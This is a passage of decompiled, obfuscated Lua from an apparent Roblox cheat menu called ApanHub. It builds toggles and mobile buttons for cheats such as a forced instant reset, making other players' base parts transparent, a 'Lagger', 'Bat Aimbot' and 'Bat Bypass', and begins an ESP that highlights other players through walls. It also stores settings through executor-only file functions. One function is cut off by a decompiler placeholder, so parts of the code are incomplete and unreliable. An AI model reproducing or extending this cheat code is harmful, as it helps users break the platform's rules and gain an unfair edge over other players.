            local x2 = x1.CFrame
            local x3 = x1.CameraType
            pcall(function() -- [fn_2_192_1_1]
                x1.CameraType = Enum.CameraType.Scriptable
                v72:BindToRenderStep(v74, Enum.RenderPriority.Camera.Value + 1, function() -- [fn_2_192_1_1_1]
                    x1.CFrame = x2
                end)
            end)
            local x4 = nil
            pcall(function() -- [fn_2_192_1_2]
                for y4, y5 in ipairs(w1:GetDescendants()) do
                    pcall(v82, y5)
                end
                x4 = w1.DescendantAdded:Connect(function(e1) -- [fn_2_192_1_2_1]
                    pcall(v82, e1)
                end)
            end)
            local x5 = nil
            local x6 = v73.CharacterAdded:Connect(function(d1) -- [fn_2_192_1_3]
                x5 = d1
            end)
            local x7 = function() -- [fn_2_192_1_4]
                pcall(function() -- [fn_2_192_1_4_1]
                    w2.PlatformStand = false
                end)
                pcall(function() -- [fn_2_192_1_4_2]
                    w2.Sit = false
                end)
                pcall(function() -- [fn_2_192_1_4_3]
                    w2.AutoRotate = true
                end)
            end
            x7()
            for x11, x12 in ipairs(w1:GetDescendants()) do
                if x12:IsA("BasePart") then
                    pcall(function() -- [fn_2_192_1_5]
                        x12.Anchored = false
                    end)
                    pcall(function() -- [fn_2_192_1_6]
                        x12.CanCollide = false
                    end)
                    continue
                end
                if not (x12.Name == "SeatWeld") then
                    continue
                end
                pcall(function() -- [fn_2_192_1_7]
                    x12:Destroy()
                end)
            end
            local x8 = os.clock()
            local x9 = function() -- [fn_2_192_1_8]
                if w3 and w3.Parent then
                    return w3
                end
                w3 = w2.RootPart or w1:FindFirstChild("HumanoidRootPart")
                if w3 and w3.Parent then
                    return w3
                end
                return nil
            end
            local x10 = os.clock() + v75
            while ((not x5) and (os.clock() < x10)) and w2.Parent do
                x7()
                pcall(function() -- [fn_2_192_1_9]
                    w2.HipHeight = 1e+30
                end)
                local x11 = x9()
                if x11 then
                    pcall(function() -- [fn_2_192_1_10]
                        x11.Anchored = false
                    end)
                    pcall(function() -- [fn_2_192_1_11]
                        x11.AssemblyLinearVelocity = Vector3.new(0, v76, 0)
                    end)
                    pcall(function() -- [fn_2_192_1_12]
                        x11.Velocity = Vector3.new(0, v76, 0)
                    end)
                end
                v72.Heartbeat:Wait()
            end
            if v77 and (not x5) then
                local x11 = -500
                pcall(function() -- [fn_2_192_1_13]
                    x11 = workspace.FallenPartsDestroyHeight
                end)
                local x12 = os.clock() + v78
                while (not x5) and (os.clock() < x12) do
                    local x13 = x9()
                    if not x13 then
                        break
                    end
                    pcall(function() -- [fn_2_192_1_14]
                        x13.CFrame = CFrame.new(0, x11 - 500, 0)
                    end)
                    pcall(function() -- [fn_2_192_1_15]
                        x13.AssemblyLinearVelocity = Vector3.new(0, -v76, 0)
                    end)
                    v72.Heartbeat:Wait()
                end
            end
            while (not x5) and ((os.clock() - x8) < v79) do
                if w2.Parent then
                    pcall(function() -- [fn_2_192_1_16]
                        w2.Health = 0
                    end)
                    pcall(function() -- [fn_2_192_1_17]
                        w2:ChangeState(Enum.HumanoidStateType.Dead)
                    end)
                end
                if w1.Parent then
                    pcall(function() -- [fn_2_192_1_18]
                        w1:BreakJoints()
                    end)
                end
                task.wait(0.1)
            end
            pcall(function() -- [fn_2_192_1_19]
                x6:Disconnect()
            end)
            if x4 then
                pcall(function() -- [fn_2_192_1_20]
                    x4:Disconnect()
                end)
            end
            pcall(function() -- [fn_2_192_1_21]
                v72:UnbindFromRenderStep(v74)
            end)
            pcall(function() -- [fn_2_192_1_22]
                x1.CameraType = ((x3 == Enum.CameraType.Scriptable) and Enum.CameraType.Custom) or x3
                if x5 then
                    local y1 = x5:FindFirstChildOfClass("Humanoid") or x5:WaitForChild("Humanoid", 5)
                    if y1 then
                        x1.CameraSubject = y1
                    end
                end
            end)
            v80 = false
            v81(false)
        end)
    end
    local v84 = function() -- [fn_2_193]
        v81(true)
        v83()
        if not v80 then
            v81(false)
        end
    end
    local v85 = Instance.new("Frame")
    v85.Name = "InstaResetPanel"
    v85.Size = UDim2.new(1, 0, 0, 56)
    v85.BackgroundColor3 = v6
    v85.BorderSizePixel = 0
    v85.LayoutOrder = 6
    v85.Parent = v45
    local v86 = Instance.new("UICorner", v85)
    v86.CornerRadius = UDim.new(0, 10)
    local v87 = Instance.new("UIStroke", v85)
    v87.Color = v8
    v87.Thickness = 1.5
    local v88 = Instance.new("TextLabel")
    v88.BackgroundTransparency = 1
    v88.Position = UDim2.new(0, 8, 0, 4)
    v88.Size = UDim2.new(0, 120, 0, 16)
    v88.Text = "INSTANT RESET"
    v88.Font = Enum.Font.GothamBold
    v88.TextSize = 11
    v88.TextColor3 = v12
    v88.TextXAlignment = Enum.TextXAlignment.Left
    v88.Parent = v85
    v52(v85, UDim2.new(0, 8, 0, 26), "Insta Reset", UDim2.new(0, 100, 0, 18))
    local v89, v90 = v51(v85, UDim2.new(1, -44, 0, 26), false, function(b1) -- [fn_2_194]
        if b1 then
            v84()
        end
    end)
    v81 = v90
    v46.InstaReset = {get = function() -- [fn_2_195]
        return v80
    end, set = function(b1) -- [fn_2_196]
        if b1 then
            v84()
        end
    end}
    v45 = v44.VISUALS
    local v72 = game:GetService("UserInputService")
    local v73 = game:GetService("RunService")
    local v74 = 0.85
    local v75 = false
    local v76 = false
    local v77 = nil
    local v78 = {}
    local v79, v80 = nil, nil
    v81 = function(b1) -- [fn_2_197]
        local w2 = b1:FindFirstChild("PlotSign")
        local w3 = w2 and w2:FindFirstChild("YourBase")
        return (w3 and w3:IsA("BillboardGui")) and (w3.Enabled == true)
    end
    local v82 = function(b1) -- [fn_2_198]
        return ((b1.R < 0.12) and (b1.G < 0.12)) and (b1.B < 0.12)
    end
    local v83 = function(b1) -- [fn_2_199]
        if not b1:IsA("BasePart") then
            return false
        end
        if v77 then
            local w2 = b1.Color
            return ((((math.abs(w2.R - v77.color.R) < 0.05) and (math.abs(w2.G - v77.color.G) < 0.05)) and (math.abs(w2.B - v77.color.B) < 0.05)) and (b1.Material == v77.material)) and (b1.Parent and (b1.Parent.Name == v77.parentName))
        end
        local w2 = b1.Size
        return v82(b1.Color) and (math.max(w2.X, w2.Y, w2.Z) >= 8)
    end
    local v84 = function(b1) -- [fn_2_200]
        if not v78[b1] then
            v78[b1] = true
        end
        b1.LocalTransparencyModifier = v74
    end
    local v85 = function() -- [fn_2_201]
        local w1 = workspace:FindFirstChild("Plots")
        if not w1 then
            return
        end
        for w5, w6 in ipairs(w1:GetChildren()) do
            if not (w6:IsA("Model") and (not v81(w6))) then
                continue
            end
            for w10, w11 in ipairs(w6:GetDescendants()) do
                if not (v83(w11)) then
                    continue
                end
                v84(w11)
            end
        end
    end
    local v86 = function() -- [fn_2_202]
        for w4 in pairs(v78) do
            pcall(function() -- [fn_2_202_1]
                w4.LocalTransparencyModifier = 0
            end)
        end
        v78 = {}
    end
    local v87 = function(b1) -- [fn_2_203]
        v75 = b1
        if v79 then
            v79:Disconnect()
            v79 = nil
        end
        if v80 then
            v80:Disconnect()
            v80 = nil
        end
        if b1 then
            pcall(v85)
            local w2 = 0
            v79 = v73.Heartbeat:Connect(function(c1) -- [fn_2_203_1]
                w2 = w2 + c1
                if w2 >= 0.5 then
                    w2 = 0
                    pcall(v85)
                end
            end)
            local w3 = workspace:FindFirstChild("Plots")
            if w3 then
                v80 = w3.DescendantAdded:Connect(function(c1) -- [fn_2_203_2]
                    task.defer(function() -- [fn_2_203_2_1]
                        if (v75 and c1:IsA("BasePart")) and v83(c1) then
                            local y1 = c1:FindFirstAncestorOfClass("Model")
                            while y1 and (y1.Parent ~= w3) do
                                y1 = y1.Parent
                            end
                            if y1 and (not v81(y1)) then
                                v84(c1)
                            end
                        end
                    end)
                end)
            end
        else
            v86()
        end
    end
    v72.InputBegan:Connect(function(b1, b2) -- [fn_2_204]
        if not v76 then
            return
        end
        if (b1.UserInputType ~= Enum.UserInputType.MouseButton1) and (b1.UserInputType ~= Enum.UserInputType.Touch) then
            return
        end
        local w3 = workspace.CurrentCamera
        local w4 = b1.Position
        local w5 = w3:ViewportPointToRay(w4.X, w4.Y)
        local w6 = RaycastParams.new()
        w6.FilterType = Enum.RaycastFilterType.Exclude
        w6.FilterDescendantsInstances = {v3.Character}
        local w7 = workspace:Raycast(w5.Origin, w5.Direction * 500, w6)
        if (w7 and w7.Instance) and w7.Instance:IsA("BasePart") then
            v76 = false
            local w8 = w7.Instance
            v77 = {color = w8.Color, material = w8.Material, parentName = (w8.Parent and w8.Parent.Name) or ""}
            v86()
            if v75 then
                pcall(v85)
            end
            print("[Hide Horn] выбран:", w8:GetFullName())
        end
    end)
    local v88 = Instance.new("Frame")
    v88.Name = "HideHornPanel"
    v88.Size = UDim2.new(1, 0, 0, 84)
    v88.BackgroundColor3 = v6
    v88.BorderSizePixel = 0
    v88.LayoutOrder = 7
    v88.Parent = v45
    Instance.new("UICorner", v88).CornerRadius = UDim.new(0, 10)
    local v89 = Instance.new("UIStroke", v88)
    v89.Color = v8
    v89.Thickness = 1.5
    local v90 = Instance.new("TextLabel")
    v90.BackgroundTransparency = 1
    v90.Position = UDim2.new(0, 8, 0, 4)
    v90.Size = UDim2.new(0, 140, 0, 16)
    v90.Text = "HIDE HORN"
    v90.Font = Enum.Font.GothamBold
    v90.TextSize = 11
    v90.TextColor3 = v12
    v90.TextXAlignment = Enum.TextXAlignment.Left
    v90.Parent = v88
    v52(v88, UDim2.new(0, 8, 0, 26), "Horn Transparent", UDim2.new(0, 120, 0, 18))
    local v91, v92 = v51(v88, UDim2.new(1, -44, 0, 26), false, function(b1) -- [fn_2_205]
        v87(b1)
    end)
    local v93 = v53(v88, UDim2.new(0, 8, 0, 54), UDim2.new(0, 90, 0, 22), "PICK HORN", false)
    v93.TextSize = 9
    v93.MouseButton1Click:Connect(function() -- [fn_2_206]
        v76 = true
        v93.Text = "TAP HORN..."
        task.delay(8, function() -- [fn_2_206_1]
            if v76 then
                v76 = false
            end
            v93.Text = "PICK HORN"
        end)
    end)
    local v94 = v53(v88, UDim2.new(0, 104, 0, 54), UDim2.new(0, 70, 0, 22), "RESET", false)
    v94.TextSize = 9
    v94.MouseButton1Click:Connect(function() -- [fn_2_207]
        v77 = nil
        v86()
        if v75 then
            pcall(v85)
        end
    end)
    v46.HideHorn = {get = function() -- [fn_2_208]
        return v75
    end, set = function(b1) -- [fn_2_209]
        v87(b1)
        v92(b1)
    end}
    v45 = v44.MAIN
    v45 = v44.VISUALS
    local v72 = game:GetService("RunService")
    local v73 = false
    local v74 = {}
    local v75 = nil
    local v76 = nil
    local v77 = function() -- [fn_2_210]
        if v75 then
            v75:Disconnect()
            v75 = nil
        end
        for w4, w5 in ipairs(v74) do
            pcall(function() -- [fn_2_210_1]
                w5:Destroy()
            end)
        end
        table.clear(v74)
    end
    local v78 = function(b1) -- [fn_2_211]
        v77()
        if (not v73) or (not b1) then
            return
        end
        local w2 = b1:FindFirstChild("HumanoidRootPart")
        local w3 = b1:FindFirstChildOfClass("Humanoid")
        if (not w2) or (not w3) then
            return
        end
        local w4 = Instance.new("Attachment")
        w4.Name = "ApanTrailA0"
        w4.Position = Vector3.new(-0.35, -2.4, 0)
        w4.Parent = w2
        local w5 = Instance.new("Attachment")
        w5.Name = "ApanTrailA1"
        w5.Position = Vector3.new(0.35, -2.4, 0)
        w5.Parent = w2
        local w6 = Instance.new("Trail")
        w6.Name = "ApanRainbowTrail"
        w6.Attachment0 = w4
        w6.Attachment1 = w5
        w6.Lifetime = 0.55
        w6.MinLength = 0.12
        w6.LightEmission = 1
        w6.LightInfluence = 0
        w6.WidthScale = NumberSequence.new({NumberSequenceKeypoint.new(0, 1), NumberSequenceKeypoint.new(1, 0)})
        w6.Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0, 0.05), NumberSequenceKeypoint.new(1, 1)})
        w6.Color = ColorSequence.new({ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 60, 60)), ColorSequenceKeypoint.new(0.2, Color3.fromRGB(255, 180, 40)), ColorSequenceKeypoint.new(0.4, Color3.fromRGB(60, 255, 90)), ColorSequenceKeypoint.new(0.6, Color3.fromRGB(50, 180, 255)), ColorSequenceKeypoint.new(0.8, Color3.fromRGB(160, 70, 255)), ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 60, 200))})
        w6.Enabled = false
        w6.Parent = w2
        table.insert(v74, w6)
        table.insert(v74, w4)
        table.insert(v74, w5)
        local w7 = 0
        v75 = v72.Heartbeat:Connect(function(c1) -- [fn_2_211_1]
            if (not v73) or (not w2.Parent) then
                return
            end
            local x2 = w2.AssemblyLinearVelocity.Magnitude
            local x3 = (x2 > 6) or (w3.MoveDirection.Magnitude > 0.08)
            w6.Enabled = x3
            w7 = (w7 + (c1 * 0.7)) % 1
            local x4 = Color3.fromHSV(w7, 0.95, 1)
            local x5 = Color3.fromHSV((w7 + 0.33) % 1, 0.95, 1)
            local x6 = Color3.fromHSV((w7 + 0.66) % 1, 0.95, 1)
            w6.Color = ColorSequence.new({ColorSequenceKeypoint.new(0, x4), ColorSequenceKeypoint.new(0.5, x5), ColorSequenceKeypoint.new(1, x6)})
        end)
    end
    local v79 = function(b1) -- [fn_2_212]
        v73 = b1 == true
        if not v73 then
            v77()
            return
        end
        if v3.Character then
            v78(v3.Character)
        end
    end
    v76 = v3.CharacterAdded:Connect(function(b1) -- [fn_2_213]
        task.wait(0.3)
        if v73 then
            v78(b1)
        end
    end)
    local v80 = Instance.new("Frame")
    v80.Name = "RainbowTrailPanel"
    v80.Size = UDim2.new(1, 0, 0, 52)
    v80.BackgroundColor3 = v6
    v80.BorderSizePixel = 0
    v80.LayoutOrder = 9
    v80.Parent = v45
    Instance.new("UICorner", v80).CornerRadius = UDim.new(0, 10)
    Instance.new("UIStroke", v80).Color = v8
    local v81 = Instance.new("TextLabel")
    v81.BackgroundTransparency = 1
    v81.Position = UDim2.new(0, 8, 0, 4)
    v81.Size = UDim2.new(0, 140, 0, 14)
    v81.Text = "RAINBOW TRAIL"
    v81.Font = Enum.Font.GothamBold
    v81.TextSize = 11
    v81.TextColor3 = v12
    v81.TextXAlignment = Enum.TextXAlignment.Left
    v81.Parent = v80
    v52(v80, UDim2.new(0, 8, 0, 24), "Rainbow Trail", UDim2.new(0, 110, 0, 18))
    local v82, v83 = v51(v80, UDim2.new(1, -44, 0, 24), false, function(b1) -- [fn_2_214]
        v79(b1)
    end)
    v46.RainbowTrail = {get = function() -- [fn_2_215]
        return v73
    end, set = function(b1) -- [fn_2_216]
        v83(b1 == true)
        v79(b1)
    end}
    v45 = v44.MAIN
    v45 = v44.VISUALS
    local v72 = game:GetService("RunService")
    local v73 = game:GetService("TweenService")
    local v74 = 60
    local v75 = {{name = "DropBR", text = "DROP\nBR"}, {name = "AutoLeft", text = "AUTO\nLEFT"}, {name = "AutoRight", text = "AUTO\nRIGHT"}, {name = "TpDown", text = "TP\nDOWN"}, {name = "Carry", text = "CARRY\nSPD"}, {name = "Lagger1", text = "LAGGER\nNORMAL"}, {name = "Lagger2", text = "LAGGER\nCARRY"}, {name = "BatV2", text = "TP\nBAT"}, {name = "InstaReset", text = "INSTA\nRESET"}, {name = "BatBypass", text = "BAT\nBYPASS"}, {name = "BatAimbot", text = "BAT\nAIMBOT"}}
    local v76 = Instance.new("ScreenGui")
    v76.Name = "ApanMobilePanel"
    v76.ResetOnSpawn = false
    v76.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
    v76.IgnoreGuiInset = true
    v76.DisplayOrder = 40
    v76.Parent = v3:WaitForChild("PlayerGui")
    local v77 = {}
    local v78 = false
    local v79 = function() -- [fn_2_217]
        local w1 = workspace.CurrentCamera
        return (w1 and w1.ViewportSize) or Vector2.new(800, 600)
    end
    v47.buttonScale = 1
    local v80 = function(b1, b2) -- [fn_2_218]
        local w3 = v79()
        local w4 = v74 * v47.buttonScale
        local t5 = math.clamp(b1, 6, math.max(6, (w3.X - w4) - 6))
        local t6 = math.clamp(b2, 6, math.max(6, (w3.Y - w4) - 6))
        --[[ VM op 111 could not be rendered (loop with operand-dependent bounds that are not constant); operands 5 1 6 0 0 ]]
    end
    local v81 = function(b1, b2) -- [fn_2_219]
        local w3 = Instance.new("Frame")
        w3.BackgroundTransparency = 1
        w3.BorderSizePixel = 0
        w3.Size = UDim2.fromOffset(22, 22)
        w3.ZIndex = 12
        if b2 then
            w3.AnchorPoint = Vector2.new(1, 1)
            w3.Position = UDim2.new(1, -2, 1, -2)
        else
            w3.Position = UDim2.fromOffset(2, 2)
        end
        w3.Parent = b1
        local w4 = {}
        local w5 = (b2 and {"•", "·"}) or {"·", "•"}
        for w9, w10 in ipairs(w5) do
            local w11 = Instance.new("TextLabel")
            w11.BackgroundTransparency = 1
            w11.Size = UDim2.fromOffset(14, 14)
            w11.Position = UDim2.fromOffset((w9 - 1) * 6, (w9 - 1) * 5)
            w11.Font = Enum.Font.GothamBold
            w11.TextSize = ((w9 == 1) and 13) or 10
            w11.Text = w10
            w11.TextColor3 = v10
            w11.TextTransparency = 0.05
            w11.TextStrokeTransparency = 0.55
            w11.TextStrokeColor3 = v8
            w11.ZIndex = 13
            w11.Parent = w3
            w4[(#w4) + 1] = w11
        end
        return w4
    end
    local v82 = function(b1, b2) -- [fn_2_220]
        local w3 = (b2 and v10) or v11
        for w7, w8 in ipairs(b1.web) do
            if not (w8:IsA("TextLabel")) then
                continue
            end
            w8.TextColor3 = w3
            w8.TextTransparency = (b2 and 0) or 0.12
        end
        local w4 = (b2 and v9) or v5
        b1.btn.BackgroundColor3 = w4
        b1.label.TextColor3 = (b2 and Color3.new(1, 1, 1)) or v10
        b1.status.Text = (b2 and "ON") or "OFF"
        b1.status.TextColor3 = (b2 and v12) or v11
        if b1.stroke then
            b1.stroke.Color = (b2 and v12) or v8
            b1.stroke.Thickness = (b2 and 2) or 1.5
        end
    end
    for v86, v87 in ipairs(v75) do
        local v88 = Instance.new("TextButton")
        v88.Name = v87.name
        v88.Size = UDim2.fromOffset(v74, v74)
        local v89 = v79()
        local v90 = math.max(1, math.floor((v89.Y - 90) / (v74 + 8)))
        local v91 = math.floor((v86 - 1) / v90)
        local v92 = (v86 - 1) % v90
        local v93, v94 = v80(((v89.X - v74) - 16) - (v91 * (v74 + 8)), 90 + (v92 * (v74 + 8)))
        v88.Position = UDim2.fromOffset(v93, v94)
        v88.BackgroundColor3 = v5
        v88.BorderSizePixel = 0
        v88.Text = ""
        v88.AutoButtonColor = false
        v88.Active = true
        v88.ZIndex = 10
        v88.ClipsDescendants = true
        v88.Parent = v76
        local v95 = Instance.new("UICorner", v88)
        v95.CornerRadius = UDim.new(0, 11)
        local v96 = Instance.new("UIStroke", v88)
        v96.Color = v12
        v96.Thickness = 1.5
        local v97 = Instance.new("UIScale", v88)
        v97.Scale = v47.buttonScale
        local v98 = Instance.new("TextLabel")
        v98.BackgroundTransparency = 1
        v98.Position = UDim2.fromOffset(4, 19)
        v98.Size = UDim2.new(1, -8, 0, 32)
        v98.Text = v87.text
        v98.Font = Enum.Font.GothamBold
        v98.TextSize = 10
        v98.TextWrapped = true
        v98.TextColor3 = v10
        v98.ZIndex = 11
        v98.Parent = v88
        local v99 = Instance.new("TextLabel")
        v99.BackgroundTransparency = 1
        v99.Position = UDim2.fromOffset(4, 46)
        v99.Size = UDim2.new(1, -8, 0, 10)
        v99.Text = "OFF"
        v99.Font = Enum.Font.GothamBold
        v99.TextSize = 8
        v99.TextColor3 = v11
        v99.ZIndex = 11
        v99.Parent = v88
        local v100 = v81(v88, false)
        for v104, v105 in ipairs(v81(v88, true)) do
            v100[(#v100) + 1] = v105
        end
        local v101 = {btn = v88, label = v98, status = v99, name = v87.name, scale = v97, web = v100, stroke = v96}
        v77[(#v77) + 1] = v101
        local v102, v103, v104, v105 = nil, nil, nil, 0
        v88.InputBegan:Connect(function(b1) -- [fn_2_221]
            if v102 then
                return
            end
            if (b1.UserInputType ~= Enum.UserInputType.MouseButton1) and (b1.UserInputType ~= Enum.UserInputType.Touch) then
                return
            end
            local w2, w3, w4, w5 = b1, b1.Position, v88.Position, 0
            v102 = w2
            v103 = w3
            v104 = w4
            v105 = w5
        end)
        v2.InputChanged:Connect(function(b1) -- [fn_2_222]
            if not v102 then
                return
            end
            if v102.UserInputType == Enum.UserInputType.Touch then
                if b1 ~= v102 then
                    return
                end
            elseif b1.UserInputType ~= Enum.UserInputType.MouseMovement then
                return
            end
            local w2 = b1.Position - v103
            v105 = math.max(v105, w2.Magnitude)
            if ((v105 >= 8) and (not v47.uiLocked)) and (not v47.buttonsLocked) then
                local w3, w4 = v80(v104.X.Offset + w2.X, v104.Y.Offset + w2.Y)
                v88.Position = UDim2.fromOffset(w3, w4)
            end
        end)
        v2.InputEnded:Connect(function(b1) -- [fn_2_223]
            if not v102 then
                return
            end
            if (v102.UserInputType == Enum.UserInputType.Touch) and (b1 ~= v102) then
                return
            end
            if (v102.UserInputType == Enum.UserInputType.MouseButton1) and (b1.UserInputType ~= Enum.UserInputType.MouseButton1) then
                return
            end
            local w2 = v105 < 8
            v102 = nil
            if w2 then
                local w3 = v46[v87.name]
                if w3 then
                    local w4, w5 = pcall(function() -- [fn_2_223_1]
                        w3.set(not w3.get())
                    end)
                    if not w4 then
                        warn("[Apan Button] " .. (v87.name .. (": " .. tostring(w5))))
                    end
                end
            end
        end)
    end
    v72.Heartbeat:Connect(function() -- [fn_2_224]
        for w4, w5 in ipairs(v77) do
            local w6 = v46[w5.name]
            v82(w5, (w6 and w6.get()) or false)
        end
    end)
    v47.applyButtonScale = function(b1) -- [fn_2_225]
        v47.buttonScale = b1
        for w5, w6 in ipairs(v77) do
            w6.scale.Scale = b1
            local w7, w8 = v80(w6.btn.Position.X.Offset, w6.btn.Position.Y.Offset)
            w6.btn.Position = UDim2.fromOffset(w7, w8)
        end
    end
    v47.getButtons = function() -- [fn_2_226]
        local w1 = {}
        for w5, w6 in ipairs(v77) do
            w1[w6.name] = {x = w6.btn.Position.X.Offset, y = w6.btn.Position.Y.Offset}
        end
        return w1
    end
    v47.setButtons = function(b1) -- [fn_2_227]
        for w5, w6 in ipairs(v77) do
            local w7 = b1[w6.name]
            if not (((type(w7) == "table") and tonumber(w7.x)) and tonumber(w7.y)) then
                continue
            end
            local w8, w9 = v80(w7.x, w7.y)
            w6.btn.Position = UDim2.fromOffset(w8, w9)
        end
    end
    v83 = {}
    v83 = function(b1) -- [fn_2_228]
        v78 = b1
        for w5, w6 in ipairs(v77) do
            w6.btn.Visible = not b1
        end
    end
    local v84 = Instance.new("Frame")
    v84.Name = "InterfacePanel"
    v84.Size = UDim2.new(1, 0, 0, 122)
    v84.BackgroundColor3 = v6
    v84.BorderSizePixel = 0
    v84.LayoutOrder = 1
    v84.Parent = v45
    local v85 = Instance.new("UICorner", v84)
    v85.CornerRadius = UDim.new(0, 10)
    local v86 = Instance.new("UIStroke", v84)
    v86.Color = v8
    v86.Thickness = 1.5
    local v87 = Instance.new("TextLabel")
    v87.BackgroundTransparency = 1
    v87.Position = UDim2.new(0, 8, 0, 4)
    v87.Size = UDim2.new(0, 100, 0, 16)
    v87.Text = "INTERFACE"
    v87.Font = Enum.Font.GothamBold
    v87.TextSize = 11
    v87.TextColor3 = v12
    v87.TextXAlignment = Enum.TextXAlignment.Left
    v87.Parent = v84
    v52(v84, UDim2.new(0, 8, 0, 26), "Lock UI", UDim2.new(0, 100, 0, 18))
    v51(v84, UDim2.new(1, -44, 0, 26), false, function(b1) -- [fn_2_229]
        v47.uiLocked = b1
    end)
    v52(v84, UDim2.new(0, 8, 0, 58), "Hide Button", UDim2.new(0, 100, 0, 18))
    v51(v84, UDim2.new(1, -44, 0, 58), false, function(b1) -- [fn_2_230]
        v83(b1)
    end)
    local v88 = v52(v84, UDim2.new(0, 8, 0, 90), "Lock Mobile Buttons", UDim2.new(0, 92, 0, 18))
    v88.TextSize = 9
    v51(v84, UDim2.new(1, -44, 0, 90), false, function(b1) -- [fn_2_231]
        v47.buttonsLocked = b1
    end)
    local v89 = {}
    local v90 = {}
    local v91 = {"DropBR", "AutoLeft", "AutoRight", "TpDown", "Carry", "Lagger1", "Lagger2", "BatV2", "InstaReset", "BatBypass"}
    local v92 = math.ceil((#v91) / 2)
    local v93 = Instance.new("Frame")
    v93.Name = "ButtonsVisibilityPanel"
    v93.Size = UDim2.new(1, 0, 0, 24 + (v92 * 24))
    v93.BackgroundColor3 = v6
    v93.BorderSizePixel = 0
    v93.LayoutOrder = 15
    v93.Parent = v45
    local v94 = Instance.new("UICorner", v93)
    v94.CornerRadius = UDim.new(0, 10)
    local v95 = Instance.new("UIStroke", v93)
    v95.Color = v8
    v95.Thickness = 1.5
    local v96 = Instance.new("TextLabel")
    v96.BackgroundTransparency = 1
    v96.Position = UDim2.new(0, 8, 0, 4)
    v96.Size = UDim2.new(0, 140, 0, 16)
    v96.Text = "BUTTONS VISIBILITY"
    v96.Font = Enum.Font.GothamBold
    v96.TextSize = 11
    v96.TextColor3 = v12
    v96.TextXAlignment = Enum.TextXAlignment.Left
    v96.Parent = v93
    for v100, v101 in ipairs(v91) do
        local v102 = (v100 - 1) % 2
        local v103 = math.floor((v100 - 1) / 2)
        local v104 = v53(v93, UDim2.new(0, 6 + (v102 * 68), 0, 22 + (v103 * 24)), UDim2.new(0, 64, 0, 20), v101, true)
        v104.TextSize = 8
        local v105 = function() -- [fn_2_232]
            local w1 = not v89[v101]
            v104.BackgroundColor3 = (w1 and v9) or v5
            v104.TextColor3 = (w1 and v10) or v11
            local w2 = v104:FindFirstChildOfClass("UIStroke")
            if w2 then
                w2.Color = (w1 and v8) or v7
            end
        end
        v90[v101] = v105
        v104.MouseButton1Click:Connect(function() -- [fn_2_233]
            v89[v101] = not v89[v101]
            v105()
            for w4, w5 in ipairs(v77) do
                if not (w5.name == v101) then
                    continue
                end
                w5.btn.Visible = (not v89[v101]) and (not v78)
            end
        end)
    end
    local v97 = function(b1) -- [fn_2_234]
        if type(b1) ~= "table" then
            return
        end
        for w5, w6 in ipairs(v91) do
            v89[w6] = (b1[w6] and true) or nil
            if not (v90[w6]) then
                continue
            end
            v90[w6]()
        end
        for w5, w6 in ipairs(v77) do
            w6.btn.Visible = (not v78) and (not v89[w6.name])
        end
    end
    v47.getHiddenButtons = function() -- [fn_2_235]
        local w1 = {}
        for w5, w6 in ipairs(v91) do
            if not (v89[w6]) then
                continue
            end
            w1[w6] = true
        end
        return w1
    end
    v47.setHiddenButtons = v97
    pcall(function() -- [fn_2_236]
        local w1 = "ApanHub_" .. (tostring(v3.UserId) .. ".json")
        if ((type(isfile) == "function") and (type(readfile) == "function")) and isfile(w1) then
            local w2 = game:GetService("HttpService"):JSONDecode(readfile(w1))
            if type(w2) == "table" then
                v97(w2.hiddenButtons)
            end
        end
    end)
    v83 = function(b1) -- [fn_2_237]
        v78 = b1
        for w5, w6 in ipairs(v77) do
            w6.btn.Visible = (not b1) and (not v89[w6.name])
        end
    end
    v45 = v44.MAIN
    v45 = v44.VISUALS
    local v72 = game:GetService("RunService")
    local v73 = v3
    local v74 = v4.THEMES[v4.themeName].ESP
    local v75 = function() -- [fn_2_238]
        local w1, w2 = pcall(function() -- [fn_2_238_1]
            return game:GetService("CoreGui")
        end)
        if w1 and w2 then
            local w3 = pcall(function() -- [fn_2_238_2]
                local x1 = Instance.new("Folder")
                x1.Parent = w2
                x1:Destroy()
            end)
            if w3 then
                return w2
            end
        end
        return v73:WaitForChild("PlayerGui")
    end
    local v76 = false
    local v77 = {}
    local v78, v79, v80 = nil, nil, nil
    v81 = function(b1) -- [fn_2_239]
        local w2 = v77[b1]
        if w2 then
            if w2.highlight then
                pcall(function() -- [fn_2_239_1]
                    w2.highlight:Destroy()
                end)
            end
            if w2.tag then
                pcall(function() -- [fn_2_239_2]
                    w2.tag:Destroy()
                end)
            end
            v77[b1] = nil
        end
    end
    local v82 = function(b1) -- [fn_2_240]
        if (b1 == v73) or v77[b1] then
            return
        end
        local w2 = v75()
        local w3 = Instance.new("Highlight")
        w3.Name = "ApanESP_Highlight"
        w3.FillColor = v74
        w3.OutlineColor = Color3.new(0, 0, 0)
        w3.FillTransparency = 0.12
        w3.OutlineTransparency = 0.18
        w3.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
        w3.Parent = w2
        local w4 = Instance.new("BillboardGui")
        w4.Name = "ApanESP_Name"
        w4.Size = UDim2.new(0, 170, 0, 28)
        w4.StudsOffset = Vector3.new(0, 1.3, 0)
        w4.AlwaysOnTop = true
        w4.Parent = w2
        local w5 = Instance.new("TextLabel")
        w5.Size = UDim2.new(1, 0, 1, 0)
        w5.BackgroundTransparency = 1
        w5.Text = b1.Name
        w5.TextColor3 = v74
        w5.TextSize = 15
        w5.Font = Enum.Font.GothamBold
        w5.TextStrokeColor3 = Color3.new(0, 0, 0)
        w5.TextStrokeTransparency = 0
        w5.Parent = w4
        v77[b1] = {highlight = w3, tag = w4}
    end
    local v83 = function(b1, b2) -- [fn_2_241]
        local w3 = b1.Character
        local w4 = w3 and w3:FindFirstChildOfClass("Humanoid")
        local w5 = w3 and ((w3:FindFirstChild("HumanoidRootPart") or w3.PrimaryPart) or w3:FindFirstChild("Head"))
        if (w3 and w5) and ((not w4) or (w4.Health > 0)) then
            b2.highlight.Adornee = w3
            b2.highlight.Enabled = true
            b2.tag.Adornee = w5
            b2.tag.Enabled = true
        else
            b2.highlight.Adornee = nil
            b2.highlight.Enabled = false
            b2.tag.Enabled = false
        end
    end
    local v84 = function() -- [fn_2_242]
        v76 = false
        if v78 then
            v78:Disconnect()
            v78 = nil
        end
        if v79 then
            v79:Disconnect()
            v79 = nil
        end
        if v80 then
            v80:Disconnect()
            v80 = nil
        end
        for w4 in pairs(v77) do
            v81(w4)
        end
    end
    local v85 = function() -- [fn_2_243]
        if v76 then
